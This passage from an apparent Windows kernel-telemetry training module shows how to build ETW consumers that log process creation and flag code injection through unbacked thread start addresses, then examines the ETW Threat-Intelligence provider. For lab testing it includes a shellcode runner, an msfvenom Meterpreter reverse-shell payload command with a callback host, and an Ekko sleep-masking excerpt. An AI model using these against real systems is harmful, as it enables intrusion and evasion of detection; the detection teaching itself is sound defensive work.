        std::cout << "\t[*] PPID: " << parentProcessId << std::endl;

        if (FileTimeToSystemTime(&createTime, &st)) {
			std::wcout << L"\t[*] CreateTime: " << st.wYear << L"/" << st.wMonth << L"/" << st.wDay << L" " << st.wHour << L":" << st.wMinute << L":" << st.wSecond << std::endl;
        }

        std::cout << "\t[*] SessionId: " << sessionId << std::endl;
        std::wcout << "\t[*] ImageName: " << imageName << std::endl;

        std::cout << "\n" << std::endl;      
    }
}
```

Once the callback has been built, we'll register a new tracing session, which we'll name `KernelProcessTrace`, and specify the provider we're interested in. We then specify that we only want to be notified of events relating to process creation, i.e., `WINEVENT_KEYWORD_PROCESS`, whose mask is `0x10`, and register our callback to it:

```cpp
void ConsumeMicrosoftKernelProcessEvents() {

    user_trace windowsKernelTrace(L"MicrosoftWindowsKernelProcessConsumer");
    provider<> windowsKernelTraceProvider(L"Microsoft-Windows-Kernel-Process");

    windowsKernelTraceProvider.any(0x10); // WINEVENT_KEYWORD_PROCESS
    windowsKernelTraceProvider.add_on_event_callback([](const EVENT_RECORD& record, const trace_context& trace_context) {
        ProcessMicrosoftKernelProcessEvent(record, trace_context);
    });

    windowsKernelTrace.enable(windowsKernelTraceProvider);
    windowsKernelTrace.start();
}
```

You can compile the program by right-clicking on the "`KernelProcessProvider`" project within the Visual Studio solution, then selecting "Build". Once compiled, the program will be located at:

`C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\KernelProcessProvider.exe`.

![GIF showcasing the compilation of KernelProcessProvider in Visual Studio.](images/module-303-014.gif)

Once launched, the consumer will display, through the callback, information about each process started on the system, including its PID and PPID, date and time of creation, and path to its image file:

![Console output showing process creation details. Includes ProcessStart events with PID, PPID, CreateTime, SessionId, and ImageName for processes like regedit.exe, ctfmon.exe, and chrome.exe.](images/module-303-013.png)

---

## ETW Stack Tracing: Code Injection

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>EtwStackTracing</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\ETW-Artefacts\EtwStackTracing.sln</code>) contains all of the code demonstrated here.</p>
    </div>
</div>

We will now explore a basic detection method for process injection, with a focus on the MITRE ATT\&CK technique [T1055 (Process Injection)](https://attack.mitre.org/techniques/T1055/). In the upcoming example, we will illustrate how a local code injection into a host process's memory can be detected by analyzing the thread's call stack.

Code injection remains one of the most prevalent techniques used by attackers on Windows systems. It is frequently employed by ransomware groups such as Ryuk and BlackByte, as well as by command-and-control tools like Metasploit, Sliver, and Cobalt Strike. More broadly, it is a core tactic for many malware families, making it the top-ranked technique in the MITRE ATT\&CK framework for 2024.

![Top 10 MITRE ATT&CK Techniques for 2024, ranked by prevalence in malware samples. Includes techniques like T1055 Process Injection, T1059 Command and Scripting Interpreter, and T1555 Credentials from Password Stores. Each technique shows a percentage, rank, and associated tactics such as Defense Evasion, Execution, and Credential Access.](images/module-303-015.png)

A thread's call stack can reveal useful details about its execution state. We'll keep it simple in this first example. First, we'll show how to capture the stack at the moment the thread emits an ETW event (i.e., its creation). Then, we'll capture it at thread creation to detect unbacked start addresses, which are `indicators of code injection`. Instead of deeply analyzing the address (e.g., verifying it isn't backed by `ntdll.dll`), we'll simply check whether it's backed by a module that follows the typical Windows addressing pattern for native DLLs that are mapped onto a process's memory space.

Let's take a look at a basic example of local shellcode injection on Windows. The code allocates an `RWX` memory region, copies the shellcode into it, and executes it by directly dereferencing its address:

```cpp
#include <windows.h>

int main() {
	unsigned char shellcode[] = "\x8a\x7b\xf1..."
		
	void* exec = VirtualAlloc(0, sizeof(shellcode), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
	memcpy(exec, shellcode, sizeof(shellcode));
	((void(*)())exec)();

	return 0;
}
```

To showcase this technique, we can also generate a payload using Metasploit (on PwnBox), as it relies on code injection to operate:

```shell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.224 LPORT=4444 -f exe -o msfpayload.exe
```

On the target VM (`ACADEMY-KERNELTELEM-DEV`), copy the file using scp in the `C:/Temp` location.

```shell
scp msfpayload.exe Administrator@10.10.15.225:C:/Temp
```

On the ETW consumer side, we can specify to `KrabsETW` that we wish to have access to the state of the call stack when the event is emitted. To do so, we add the [EVENT_ENABLE_PROPERTY_STACK_TRACE](https://learn.microsoft.com/en-us/windows/win32/api/evntrace/ns-evntrace-enable_trace_parameters) flag to the tracing session information. We also make sure to specify that we only want to retrieve information relating to thread creation or deletion (`WINEVENT_KEYWORD_THREAD`):

```cpp
void ConsumeMicrosoftKernelProcessEvents() {

    user_trace windowsKernelTrace(L"MicrosoftWindowsKernelProcessConsumer");
    provider<> windowsKernelTraceProvider(L"Microsoft-Windows-Kernel-Process");

    windowsKernelTraceProvider.trace_flags(EVENT_ENABLE_PROPERTY_STACK_TRACE);

    windowsKernelTraceProvider.any(0x20); // WINEVENT_KEYWORD_THREAD
    windowsKernelTraceProvider.add_on_event_callback([](const EVENT_RECORD& record, const trace_context& trace_context) {
        ProcessMicrosoftKernelProcessEvent(record, trace_context);
    });
  
    windowsKernelTrace.enable(windowsKernelTraceProvider);
    windowsKernelTrace.start();
}
```

The flag we've set will enable us to retrieve the state of the stack as an extension. This extension is the only one we wish to obtain, so it's located at index `0` of `ExtendedData`, the table that lists extensions. An extension will be of type [`EVENT_HEADER_EXTENDED_DATA_ITEM`](https://learn.microsoft.com/en-us/windows/win32/api/evntcons/ns-evntcons-event_header_extended_data_item). The extension relating to the state of the call stack is of type [`PEVENT_EXTENDED_ITEM_STACK_TRACE64`](https://learn.microsoft.com/en-us/windows/win32/api/evntcons/ns-evntcons-event_extended_item_stack_trace64).

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that all 3rd party functions used here, such as <code>IsUserModeAddress</code> or <code>Is64BitAddress</code>, are defined in the header file <code>utils.h</code>, which can be found at <code>C:\Kernel-Telemetry-Dev\Utility\user-mode\utils.h</code>.</p></div>
</div>

In the Windows threading model, every initialized thread begins execution at a starting address that corresponds to `RtlCreateUserThread`, which is implemented in `Ntdll.dll`. Therefore, for the last address in the call stack, i.e., the first frame, we check whether it matches the expected address range used by modules that are preloaded in 64-bit processes. This includes `Ntdll.dll`, which is typically the second module loaded into memory by the Windows loader, right after the main process image.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            We are not addresing the case of a program using the <a href="https://en.wikipedia.org/wiki/Just-in-time_compilation">JIT</a> on-the-fly compilation mechanism, which will also perform various bytecode injections.
        </p>
    </div>
</div>

We'll also choose to save the stack state and display it when we encounter an abnormal start address:

```cpp
void ProcessMicrosoftKernelProcessEvent(const EVENT_RECORD& record, const trace_context& trace_context) {

    krabs::schema schema(record, trace_context.schema_locator);
    krabs::parser parser(schema);

    SYSTEMTIME st;

    if (schema.event_id() == 3) {
        auto processId = parser.parse<uint32_t>(L"ProcessID");
        auto threadId = parser.parse<uint32_t>(L"ThreadID");

        std::vector<ULONG64> stackTrace;
        EVENT_HEADER_EXTENDED_DATA_ITEM extendedItem = record.ExtendedData[0];
        PEVENT_EXTENDED_ITEM_STACK_TRACE64 stackTrace64 = (PEVENT_EXTENDED_ITEM_STACK_TRACE64)extendedItem.DataPtr;

        uint32_t size = (extendedItem.DataSize - sizeof(ULONG64)) / sizeof(ULONG64);
        for (size_t x = 0; x < size; x++) {
            ULONG64 addr = stackTrace64->Address[x];
            stackTrace.push_back(addr);
            if (x == size - 1) {
                if (IsUserModeAddress((PVOID)addr) && Is64BitAddress((PVOID)addr)) {
                    if (((ULONG64)(addr >> 36)) != 0x7FF) {
                        std::cout << "[!] Unbacked thread start address detected -> 0x" << std::hex << addr << std::endl;
                        std::cout << "\t[*] Process ID: " << std::dec << (DWORD)processId << std::endl; 
                        std::cout << "\t[*] Thread ID: " << std::dec << (DWORD)threadId << std::endl;
                        std::cout << "Stack Trace : " << std::endl;
                        for (int i = 0; i < stackTrace.size(); i++) {
                            std::cout << "\t[*] 0x" << std::hex << stackTrace[i] << std::endl;
                        }
                    }
                }
            }
        }
    }
}

```

After launching the consumer, we run the shellcode dropper or the Metasploit executable payload. We'll see a message indicating that it created a thread with a base address that doesn’t align with the expected `Ntdll.dll` addressing pattern, suggesting possible `code injection`:

```shell
C:\> C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\EtwStackTracing.exe

[*] ETW Stack Tracing Started

```
Once the trace is started, we can run the msf payload that we copied from the PwnBox.

![Two command prompt windows. Left window shows ETW Stack Tracing with an unbacked thread start address detected and a stack trace list. Right window shows a command prompt ready for input after running "mspayload.exe." Highlighted unbacked start address is 0x14000410a.](images/module-303-016.png)

Clearly, the stack's base address does not follow the addressing order. As we can see, this method also retrieves the addresses of kernel routines that can be distinguished by their addresses (starting with `0xFFFFF8`). Later in this module, we'll explore how to implement a similar technique directly in the `kernel`, making it more efficient than the ETW consumer-based approach, which can suffer from slight latency between event generation and reception.

Inspecting a thread's call stack at the moment an event occurs can also reveal signs of compromise or other TTPs. The call stack is a valuable tool for identifying specific patterns of call sequences associated with particular TTPs. For example, we can examine each return address within the call stack to determine whether it originated from a `call` instruction. If not, this may indicate possible exploitation through a ROP chain or stack corruption aimed at hiding suspicious frames, such as those originating from memory regions not backed by any module. Later in this module, we will explore how to analyze the call stack directly from the kernel and how to mitigate stack corruption using exploit mitigation technologies.


# Threat Intelligence Provider (ETW-TI)

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **ETW Explorer.exe**: `C:\Kernel-Telemetry-Dev\Tools\EtwExplorer\EtwExplorer.exe`

---

The second provider that collects information from the kernel is `Microsoft-Windows-Threat-Intelligence` (ETW-TI), which is widely recognized among security products. It provides an essential source of data for these tools, and with good reason.

Let's first take a look at all the events monitored and supplied by the provider using `logman`:

```shell
C:\> logman query providers Microsoft-Windows-Threat-Intelligence

Provider                                 GUID
-------------------------------------------------------------------------------
Microsoft-Windows-Threat-Intelligence    {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}

Value               Keyword              Description
-------------------------------------------------------------------------------
0x0000000000000001  KERNEL_THREATINT_KEYWORD_ALLOCVM_LOCAL
0x0000000000000002  KERNEL_THREATINT_KEYWORD_ALLOCVM_LOCAL_KERNEL_CALLER
0x0000000000000004  KERNEL_THREATINT_KEYWORD_ALLOCVM_REMOTE
0x0000000000000008  KERNEL_THREATINT_KEYWORD_ALLOCVM_REMOTE_KERNEL_CALLER
0x0000000000000010  KERNEL_THREATINT_KEYWORD_PROTECTVM_LOCAL
0x0000000000000020  KERNEL_THREATINT_KEYWORD_PROTECTVM_LOCAL_KERNEL_CALLER
0x0000000000000040  KERNEL_THREATINT_KEYWORD_PROTECTVM_REMOTE
0x0000000000000080  KERNEL_THREATINT_KEYWORD_PROTECTVM_REMOTE_KERNEL_CALLER
0x0000000000000100  KERNEL_THREATINT_KEYWORD_MAPVIEW_LOCAL
0x0000000000000200  KERNEL_THREATINT_KEYWORD_MAPVIEW_LOCAL_KERNEL_CALLER
0x0000000000000400  KERNEL_THREATINT_KEYWORD_MAPVIEW_REMOTE
0x0000000000000800  KERNEL_THREATINT_KEYWORD_MAPVIEW_REMOTE_KERNEL_CALLER
0x0000000000001000  KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_REMOTE
0x0000000000002000  KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_REMOTE_KERNEL_CALLER
0x0000000000004000  KERNEL_THREATINT_KEYWORD_SETTHREADCONTEXT_REMOTE
0x0000000000008000  KERNEL_THREATINT_KEYWORD_SETTHREADCONTEXT_REMOTE_KERNEL_CALLER
0x0000000000010000  KERNEL_THREATINT_KEYWORD_READVM_LOCAL
0x0000000000020000  KERNEL_THREATINT_KEYWORD_READVM_REMOTE
0x0000000000040000  KERNEL_THREATINT_KEYWORD_WRITEVM_LOCAL
0x0000000000080000  KERNEL_THREATINT_KEYWORD_WRITEVM_REMOTE
0x0000000000100000  KERNEL_THREATINT_KEYWORD_SUSPEND_THREAD
0x0000000000200000  KERNEL_THREATINT_KEYWORD_RESUME_THREAD
0x0000000000400000  KERNEL_THREATINT_KEYWORD_SUSPEND_PROCESS
0x0000000000800000  KERNEL_THREATINT_KEYWORD_RESUME_PROCESS
0x0000000001000000  KERNEL_THREATINT_KEYWORD_FREEZE_PROCESS
0x0000000002000000  KERNEL_THREATINT_KEYWORD_THAW_PROCESS
0x0000000004000000  KERNEL_THREATINT_KEYWORD_CONTEXT_PARSE
0x0000000008000000  KERNEL_THREATINT_KEYWORD_EXECUTION_ADDRESS_VAD_PROBE
0x0000000010000000  KERNEL_THREATINT_KEYWORD_EXECUTION_ADDRESS_MMF_NAME_PROBE
0x0000000020000000  KERNEL_THREATINT_KEYWORD_READWRITEVM_NO_SIGNATURE_RESTRICTION
0x0000000040000000  KERNEL_THREATINT_KEYWORD_DRIVER_EVENTS
0x0000000080000000  KERNEL_THREATINT_KEYWORD_DEVICE_EVENTS
0x8000000000000000  Microsoft-Windows-Threat-Intelligence/Analytic
```

It contains highly significant events for dynamic analysis tasks, including those related to `memory operations` such as `allocations`, `protection changes`, `writes`, and `reads`. Additionally, it covers events associated with `memory mappings`, [Asynchronous Procedure Call (APC)](https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls)` queuing`, and execution flow, such as thread `suspension` and `resumption`, providing comprehensive insights into a process behavior. Some of these events are suffixed with `LOCAL` or `REMOTE`, to indicate whether the event is taking place in the process `itself` (the calling process) or in a `remote` process.

All this information enables a security tool with access to this feed to develop detection logic for TTPs, as well as stealth and injection techniques. We will later examine basic examples of proof-of-concept for simple TTP detection.

Just as we did before, we can access the `Microsoft-Windows-Threat-Intelligence` manifest using `ETW Explorer`: 

![ETW Explorer interface showing details for "Microsoft-Windows-Threat-Intelligence" provider. Includes GUID, keywords (32), events (30), tasks (10), and templates (11). Search for "threat" with option to close the current manifest checked.](images/module-303-019.png)

We can then access the ETW-TI XML manifest and see all the information provided for each event:

![ETW Explorer showing XML for "Microsoft-Windows-Threat-Intelligence" provider. Includes GUID and keywords like "KERNEL_THREATINT_KEYWORD_ALLOCVM_LOCAL" with associated messages and masks.](images/module-303-018.png)

ETW Explorer also offers the "Events" view, which allows us to see the details provided by each event in a more textual format. In newer versions of Windows, there may be multiple templates associated with a single event. However, in Windows 10, the environment we are working with in this module, there is only one template per event:

![ETW Explorer Events tab listing tasks like KERNEL_THREATINT_TASK_ALLOCVM_V1 and KERNEL_THREATINT_TASK_PROTECTVM_V1. Columns include Name, Value, Version, Task, and Keyword, with corresponding details for each task.](images/module-303-017.png)

Let's take a moment to examine the type of data returned for certain events. For instance, let's consider the event with the task `KERNEL_THREATINT_TASK_ALLOCVM`. This event is triggered during the allocation of virtual memory space, such as when calling Win32 API functions like [VirtualAlloc](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc), [VirtualAllocEx](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex), or [VirtualAlloc2](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc2), and logically also during direct calls to `NtAllocateVirtualMemory`.

Let's examine the details of the template `KERNEL_THREATINT_TASK_ALLOCVMArgs_V1` from the [ETW-TI XML manifest](https://github.com/repnz/etw-providers-docs/blob/d5f68e8acda5da154ab44e405b610dd8c2ba1164/Manifests-Win10-18990/Microsoft-Windows-Threat-Intelligence.xml#L84-L109), which is associated with this task. Note that this is the same template for both events, `KERNEL_THREATINT_TASK_ALLOCVM_LOCAL` and `KERNEL_THREATINT_TASK_ALLOCVM_REMOTE`. Therefore, whether it's a local or remote allocation, the returned data is the same:

```xml
<template tid="KERNEL_THREATINT_TASK_ALLOCVMArgs_V1">
  <data name="CallingProcessId" inType="win:UInt32"/>
  <data name="CallingProcessCreateTime" inType="win:FILETIME"/>
  <data name="CallingProcessStartKey" inType="win:UInt64"/>
  <data name="CallingProcessSignatureLevel" inType="win:UInt8"/>
  <data name="CallingProcessSectionSignatureLevel" inType="win:UInt8"/>
  <data name="CallingProcessProtection" inType="win:UInt8"/>
  <data name="CallingThreadId" inType="win:UInt32"/>
  <data name="CallingThreadCreateTime" inType="win:FILETIME"/>
  <data name="TargetProcessId" inType="win:UInt32"/>
  <data name="TargetProcessCreateTime" inType="win:FILETIME"/>
  <data name="TargetProcessStartKey" inType="win:UInt64"/>
  <data name="TargetProcessSignatureLevel" inType="win:UInt8"/>
  <data name="TargetProcessSectionSignatureLevel" inType="win:UInt8"/>
  <data name="TargetProcessProtection" inType="win:UInt8"/>
  <data name="OriginalProcessId" inType="win:UInt32"/>
  <data name="OriginalProcessCreateTime" inType="win:FILETIME"/>
  <data name="OriginalProcessStartKey" inType="win:UInt64"/>
  <data name="OriginalProcessSignatureLevel" inType="win:UInt8"/>
  <data name="OriginalProcessSectionSignatureLevel" inType="win:UInt8"/>
  <data name="OriginalProcessProtection" inType="win:UInt8"/>
  <data name="BaseAddress" inType="win:Pointer"/>
  <data name="RegionSize" inType="win:Pointer"/>
  <data name="AllocationType" inType="win:UInt32"/>
  <data name="ProtectionMask" inType="win:UInt32"/>
</template>
```

The template provides detailed information about the memory allocation event. It includes all the necessary data to trace the process that initiated the memory allocation, as well as the target process of the action (which may be the calling process itself). It also contains information on the key arguments passed during the allocation action, namely `BaseAddress`, `RegionSize`, `ProtectionMask`, and `LastProtectionMask`. This information is derived from the arguments provided to the functions responsible for allocating memory, such as in this case with `VirtualAllocEx`:

```cpp
LPVOID VirtualAllocEx(
  [in]           HANDLE hProcess,           -> Will define if allocation is LOCAL or REMOTE
  [in, optional] LPVOID lpAddress,          -> BaseAddress 
  [in]           SIZE_T dwSize,             -> RegionSize
  [in]           DWORD  flAllocationType,   -> AllocationType
  [in]           DWORD  flProtect           -> ProtectionMask 
);
```

We will later see how the kernel is able to reconstruct all this data and provide it to ETW-TI. Similarly, here are the details provided by the [KERNEL_THREATINT_TASK_SETTHREADCONTEXTArgs_V1](https://github.com/repnz/etw-providers-docs/blob/d5f68e8acda5da154ab44e405b610dd8c2ba1164/Manifests-Win10-18990/Microsoft-Windows-Threat-Intelligence.xml#L200C1-L239C17) template, which contains information related to context switch operations on a local or remote thread. These operations are initiated through APIs such as [`SetThreadContext`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setthreadcontext) or [`NtSetContextThread`](http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FNT%20Objects%2FThread%2FThread%20Context%2FNtSetContextThread.html).

```xml
<template tid="KERNEL_THREATINT_TASK_SETTHREADCONTEXTArgs_V1">
      <data name="CallingProcessId" inType="win:UInt32"/>
      <data name="CallingProcessCreateTime" inType="win:FILETIME"/>
      <data name="CallingProcessStartKey" inType="win:UInt64"/>
      <data name="CallingProcessSignatureLevel" inType="win:UInt8"/>
      <data name="CallingProcessSectionSignatureLevel" inType="win:UInt8"/>
      <data name="CallingProcessProtection" inType="win:UInt8"/>
      <data name="CallingThreadId" inType="win:UInt32"/>
      <data name="CallingThreadCreateTime" inType="win:FILETIME"/>
      <data name="TargetProcessId" inType="win:UInt32"/>
      <data name="TargetProcessCreateTime" inType="win:FILETIME"/>
      <data name="TargetProcessStartKey" inType="win:UInt64"/>
      <data name="TargetProcessSignatureLevel" inType="win:UInt8"/>
      <data name="TargetProcessSectionSignatureLevel" inType="win:UInt8"/>
      <data name="TargetProcessProtection" inType="win:UInt8"/>
      <data name="TargetThreadId" inType="win:UInt32"/>
      <data name="TargetThreadCreateTime" inType="win:FILETIME"/>
      <data name="ContextFlags" inType="win:UInt32"/>
      <data name="ContextMask" inType="win:UInt16"/>
      <data name="Pc" inType="win:Pointer"/>
      <data name="Sp" inType="win:Pointer"/>
      <data name="Lr" inType="win:Pointer"/>
      <data name="Fp" inType="win:Pointer"/>
      <data name="Reg0" inType="win:Pointer"/>
      <data name="Reg1" inType="win:Pointer"/>
      <data name="Reg2" inType="win:Pointer"/>
      <data name="Reg3" inType="win:Pointer"/>
      <data name="Reg4" inType="win:Pointer"/>
      <data name="Reg5" inType="win:Pointer"/>
      <data name="Reg6" inType="win:Pointer"/>
      <data name="Reg7" inType="win:Pointer"/>
   
   		<SNIP>
   
</template>
```

Once again, we have all the necessary information to analyze a thread context switch operation. This includes the identity of the source and target processes, as well as the register values specified during the context switch. For example, we will find data such as `Pc` (Program Counter), which corresponds to `RIP`; `Sp` (Stack Pointer), which corresponds to `RSP`; and `Fp` (Frame Pointer), which corresponds to `RBP`. As for the general-purpose registers, they range from Reg0, which corresponds to `R8`, up to `Reg7`, which references `R15`.

Thread switching operations are heavily utilized by injectors that rely on thread corruption to redirect the execution flow to shellcode, or even by artifacts that alter the thread context to obscure the call stack, as seen in [Ekko](https://github.com/Cracked5pider/Ekko/blob/91c28afef00b9832cbcdddcee0298d32448a993a/Src/Ekko.c#L49-L93) (by `@Cracked5pider`). `Ekko` performs what is known as sleep masking. This artifact works by chaining function calls to execute an action at timed intervals using the `CreateTimerQueueTimer` function. The chaining of functions is done through modified contexts, which are passed to the `NtContinue` function:

```cpp
// VirtualProtect( ImageBase, ImageSize, PAGE_READWRITE, &OldProtect );
RopProtRW.Rsp  -= 8;
RopProtRW.Rip   = VirtualProtect;
RopProtRW.Rcx   = ImageBase;
RopProtRW.Rdx   = ImageSize;
RopProtRW.R8    = PAGE_READWRITE;
RopProtRW.R9    = &OldProtect;

// SystemFunction032( &Key, &Img );
RopMemEnc.Rsp  -= 8;
RopMemEnc.Rip   = SysFunc032;
RopMemEnc.Rcx   = &Img;
RopMemEnc.Rdx   = &Key;

// WaitForSingleObject( hTargetHdl, SleepTime );
RopDelay.Rsp   -= 8;
RopDelay.Rip    = WaitForSingleObject;
RopDelay.Rcx    = NtCurrentProcess();
RopDelay.Rdx    = SleepTime;

<SNIP>

CreateTimerQueueTimer( &hNewTimer, hTimerQueue, NtContinue, &RopProtRW, 100, 0, WT_EXECUTEINTIMERTHREAD );
CreateTimerQueueTimer( &hNewTimer, hTimerQueue, NtContinue, &RopMemEnc, 200, 0, WT_EXECUTEINTIMERTHREAD );
CreateTimerQueueTimer( &hNewTimer, hTimerQueue, NtContinue, &RopDelay,  300, 0, WT_EXECUTEINTIMERTHREAD );

<SNIP>
```

Although this method can be detected by other means, it still presents a limitation because a context switch with `NtContinue` does not trigger the `KERNEL_THREATINT_TASK_SETTHREADCONTEXT` event, as [it does not invoke the kernel function EtwTiLogSetContextThread](https://www.praetorian.com/blog/etw-threat-intelligence-and-hardware-breakpoints/), which pushes the event into the ETW-TI feed. Therefore, it is important to be aware that a context switch with `NtContinue` cannot be analyzed. However, `NtContinue` will trigger the `KERNEL_THREATINT_TASK_SUSPENDRESUME_PROCESS` event, as the function calls `EtwTiLogSuspendResumeProcess`. By correlating this event with other data related to the process's activity, one can raise doubts about the legitimacy of the process and suspect it of performing malicious actions. The fact that it repeatedly calls `NtContinue` becomes an interesting IOC in itself.

Note also that some of the captured functions that provoke events are directly related to undocumented system calls, for which there are no corresponding functions in the Win32 API to trigger them. For instance, the event `KERNEL_THREATINT_TASK_SUSPENDRESUME_PROCESS` is triggered when a process is stopped or resumed. Unlike `SuspendThread` and `ResumeThread`, there is no documented function to stop or resume the activity of a process. The only way to do this is through the undocumented system call functions `NtContinue`, `NtSuspendProcess`, and `NtResumeProcess`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The module's cheatsheet provides an approximate mapping table between the different ETW-TI events and some of the functions that trigger them.</p>
    </div>
</div>

The suffix `KERNEL_CALLER` in certain event keywords indicates that the operation was initiated by the kernel (e.g., through a third-party driver). For instance, the event `KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_REMOTE_KERNEL_CALLER` signifies that the kernel called an APC-related routine such as [NtQueueApcThread](https://ntdoc.m417z.com/ntqueueapcthread).

We are already starting to see why this method is much more reliable than user-mode hooks. The data is collected in a more structured way than by placing hooks on the same functions, and since it is provided by the kernel, it is much harder to tamper with.

Before we dive into the POCs, let's first take a closer look at why this feed is so valuable and prized by security products, and how it harvests the information it exposes from its sources.


# Why is ETW-TI so Special?

In this section, we'll look at `the reasons why ETW-TI is so popular within security products` and `how it can retrieve and decentralize information about low-level operations` such as memory read/write operations, memory allocation, region protection changes, thread suspension, Asynchronous Procedure Queues (APCs), and many more, making this feed a reliable and unalterable source of critical information and a robust alternative to methods that are fragile and circumventable, such as hooking `Ntdll.dll` in userland.

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>


<u>Within the **Dev and Test VMs**, we can locate the compiled sample program, and tools at the following paths:</u>

- **ntoskrnl.exe**: `C:\Kernel-Telemetry-Dev\ntoskrnl - Copy\ntoskrnl.exe`
- **ntoskrnl.exe.i64** (IDA Database for ntoskrnl.exe): `C:\Kernel-Telemetry-Dev\ntoskrnl - Copy\ntoskrnl.exe.i64`
- **VirtualAllocEx.ps1**: `C:\Kernel-Telemetry-Test\Artifacts\VirtualAllocEx.ps1`

---

Here we will focus on memory read and write operations. To complete such an operation, the call chain of a process invoking the Win32 APIs [`ReadProcessMemory`](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-readprocessmemory) or [`WriteProcessMemory`](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory) leads to the system calls [`NtReadVirtualMemory`](https://ntdoc.m417z.com/ntreadvirtualmemory) and [`NtWriteVirtualMemory`](https://ntdoc.m417z.com/ntwritevirtualmemory), which are located within the ntdll layer. We can inspect the contents of these system calls by setting the debugging context to the process with PID `3588`, for example, and examining the details of the system calls:

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>/r</code> option of <code>!process</code> triggers the loading of user-mode symbols associated with the process, including those of its DLLs.</p>
    </div>
</div>

```shell
0: kd> !process 0n3588 0 
Searching for Process with Cid == e04
PROCESS ffffd08df1e8a080
    SessionId: 1  Cid: 0e04    Peb: 510c374000  ParentCid: 13f8
    DirBase: 5d0cb000  ObjectTable: ffff9d075b71dbc0  HandleCount: 716.
    Image: powershell.exe

0: kd> .process /r /p ffffd08df1e8a080
<SNIP>

0: kd> u ntdll!NtReadVirtualMemory L5
ntdll!NtReadVirtualMemory:
00007ff8`8bccd830 4c8bd1          mov     r10,rcx
00007ff8`8bccd833 b83f000000      mov     eax,3Fh
00007ff8`8bccd838 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007ff8`8bccd840 7503            jne     ntdll!NtReadVirtualMemory+0x15 (00007ff8`8bccd845)
00007ff8`8bccd842 0f05            syscall

0: kd> u ntdll!NtWriteVirtualMemory L5
ntdll!NtWriteVirtualMemory:
00007ff8`8bccd790 4c8bd1          mov     r10,rcx
00007ff8`8bccd793 b83a000000      mov     eax,3Ah
00007ff8`8bccd798 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007ff8`8bccd7a0 7503            jne     ntdll!NtWriteVirtualMemory+0x15 (00007ff8`8bccd7a5)
00007ff8`8bccd7a2 0f05            syscall
```

Once these system calls are invoked and the transition to kernel mode occurs, the kernel handles them through its internal functions, which bear the same names: `NtReadVirtualMemory` and `NtWriteVirtualMemory`.

```shell
0: kd> u nt!NtReadVirtualMemory L2
nt!NtReadVirtualMemory:
fffff806`51678eb0 4883ec38        sub     rsp,38h
fffff806`51678eb4 488b442460      mov     rax,qword ptr [rsp+60h]

0: kd> u nt!NtWriteVirtualMemory L2
nt!NtWriteVirtualMemory:
fffff806`516d4f20 4883ec38        sub     rsp,38h
fffff806`516d4f24 488b442460      mov     rax,qword ptr [rsp+60h]
```

It is at the level of these functions that ETW-TI comes into play. To understand this, we're going to `reverse engineer the Windows kernel`, namely `ntoskrnl.exe`, which is located at `C:\Windows\System32\ntoskrnl.exe`. We will use IDA for this purpose. The development machine has IDA installed.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">A copy of the kernel is available on the DEV machine at "<code>C:\Kernel-Telemetry-Dev\ntoskrnl - Copy\</code>". This folder also contains an IDA database file (<code>i64</code>) that you can use to follow along in this section. By opening this database file, you will be able to see the labels of decompiled variables and the comments accompanying each step as described in this section.
</p>
    </div>
</div>

If we look at the surrounding functions of `NtReadVirtualMemory`'s calls on IDA by leveraging the Proximity Browser (_View -> Open subviews -> Proximity browser_), we can see a call to the `EtwTiLogReadWriteVm` function, which, as its name suggests, logs information on virtual memory read/write operations to the ETW-TI feed.

![Flowchart showing function calls related to NtReadVirtualMemory. Includes nodes like RUNTIME_FUNCTION, NtReadVirtualMemory, MiReadWriteVirtualMemory, and EtwTiLogReadWriteVm. Arrows indicate the flow between functions.](images/module-303-021.png)

